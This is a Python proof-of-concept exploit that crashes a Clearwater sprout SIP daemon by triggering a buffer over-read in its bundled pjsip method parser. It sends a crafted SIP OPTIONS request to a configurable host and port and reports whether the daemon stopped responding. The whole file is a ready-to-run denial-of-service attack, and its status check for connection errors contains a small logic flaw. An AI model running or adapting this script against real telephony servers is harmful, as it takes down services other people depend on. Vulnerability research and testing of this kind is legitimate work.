#!/usr/bin/env python3
"""PoC: global-buffer-overflow in pjsip_method_init_np() (sip_msg.c:261)
shipped in Clearwater sprout via the bundled Metaswitch pjsip fork
(pjsip-upstream, 2.1.0-svn).

Bug mechanics:
  for (i=0; i<PJ_ARRAY_SIZE(method_names); ++i) {
      if (pj_memcmp(str->ptr, method_names[i]->ptr, str->slen)==0 || ...
  }
The INPUT string length (str->slen) is used as the compare length against the
STATIC method-name literals ("INVITE" .. "OPTIONS").  Any request method longer
than a given literal reads past that literal.  E.g. "OPTIONS" (7 bytes) against
"ACK" (4 bytes incl. NUL) -> 3-byte global-buffer-overflow READ, which ASan
reports and aborts the daemon.

Control / probe:
  control : SIP request with a 4-byte method (INFO).  4 <= every literal size,
            so every pj_memcmp() stays in bounds -> daemon should reply.
  probe   : SIP request with a 7-byte method (OPTIONS). Triggers the overflow
            at the "ACK" literal -> daemon aborts (no reply / connection reset).

Usage:
  python3 poc.py control [-H 127.0.0.1] [-p 5052]
  python3 poc.py probe   [-H 127.0.0.1] [-p 5052]
  python3 poc.py both    [-H 127.0.0.1] [-p 5052]

Exit codes:
  control: 0 = got a SIP reply (daemon alive), 1 = no reply/error
  probe:   0 = no reply/reset observed (consistent with crash), 2 = daemon replied
"""

import argparse
import socket
import sys
import time


def sip_request(method: str) -> bytes:
    return (
        f"{method} sip:user@127.0.0.1:5052 SIP/2.0\r\n"
        "Via: SIP/2.0/TCP 127.0.0.1:50601;branch=z9hG4bK-0001\r\n"
        "Max-Forwards: 70\r\n"
        "From: <sip:user@127.0.0.1>;tag=tag1\r\n"
        "To: <sip:user@127.0.0.1>\r\n"
        "Call-ID: call-id-0001@127.0.0.1\r\n"
        f"CSeq: 1 {method}\r\n"
        "Contact: <sip:user@127.0.0.1:50601>\r\n"
        "Content-Length: 0\r\n"
        "\r\n"
    ).encode("latin-1")


def send_once(host: str, port: int, method: str, timeout: float = 5.0):
    """Returns (status, payload)."""
    try:
        with socket.create_connection((host, port), timeout=timeout) as s:
            s.sendall(sip_request(method))
            s.settimeout(timeout)
            try:
                data = s.recv(65536)
                if not data:
                    # recv() returned EOF: peer closed without sending data.
                    # Consistent with a daemon that died while handling us.
                    return ("closed-no-data", b"")
                return ("reply", data)
            except socket.timeout:
                return ("no-reply-timeout", b"")
            except (ConnectionResetError, BrokenPipeError):
                return ("reset", b"")
    except ConnectionRefusedError:
        return ("conn-refused", b"")
    except OSError as e:
        return (f"error:{e}", b"")


def main() -> int:
    ap = argparse.ArgumentParser(description="SIP method-parse overflow PoC (Clearwater sprout bundled pjsip)")
    ap.add_argument("mode", choices=["control", "probe", "both"])
    ap.add_argument("-H", "--host", default="127.0.0.1")
    ap.add_argument("-p", "--port", type=int, default=5052)
    args = ap.parse_args()

    if args.mode == "control":
        # Daemon may still be starting: retry the connect for a while.
        deadline = time.time() + 20
        status, data = ("conn-refused", b"")
        while time.time() < deadline:
            status, data = send_once(args.host, args.port, "INFO")
            if status == "reply":
                break
            time.sleep(1)
        print(f"[control] INFO -> {status}")
        if data:
            first_line = data.decode("latin-1", "replace").split("\r\n", 1)[0]
            print(f"[control] first line of reply: {first_line!r}")
        return 0 if status == "reply" else 1

    if args.mode == "probe":
        status, data = send_once(args.host, args.port, "OPTIONS")
        print(f"[probe] OPTIONS -> {status}")
        if data:
            first_line = data.decode("latin-1", "replace").split("\r\n", 1)[0]
            print(f"[probe] first line of reply: {first_line!r}")
        # A live daemon must not answer this; no-reply/reset/EOF == crash expected.
        return 0 if status in ("no-reply-timeout", "reset", "closed-no-data", "error:") else 2

    # both: control first (while daemon is alive), then probe.
    rc = main_control(args)
    if rc != 0:
        print("[both] control failed, aborting before probe")
        return rc
    return main_probe(args)


def main_control(args) -> int:
    deadline = time.time() + 20
    status, data = ("conn-refused", b"")
    while time.time() < deadline:
        status, data = send_once(args.host, args.port, "INFO")
        if status == "reply":
            break
        time.sleep(1)
    print(f"[control] INFO -> {status}")
    if data:
        first_line = data.decode("latin-1", "replace").split("\r\n", 1)[0]
        print(f"[control] first line of reply: {first_line!r}")
    return 0 if status == "reply" else 1


def main_probe(args) -> int:
    status, data = send_once(args.host, args.port, "OPTIONS")
    print(f"[probe] OPTIONS -> {status}")
    if data:
        first_line = data.decode("latin-1", "replace").split("\r\n", 1)[0]
        print(f"[probe] first line of reply: {first_line!r}")
    return 0 if status in ("no-reply-timeout", "reset", "closed-no-data", "error:") else 2


if __name__ == "__main__":
    sys.exit(main())
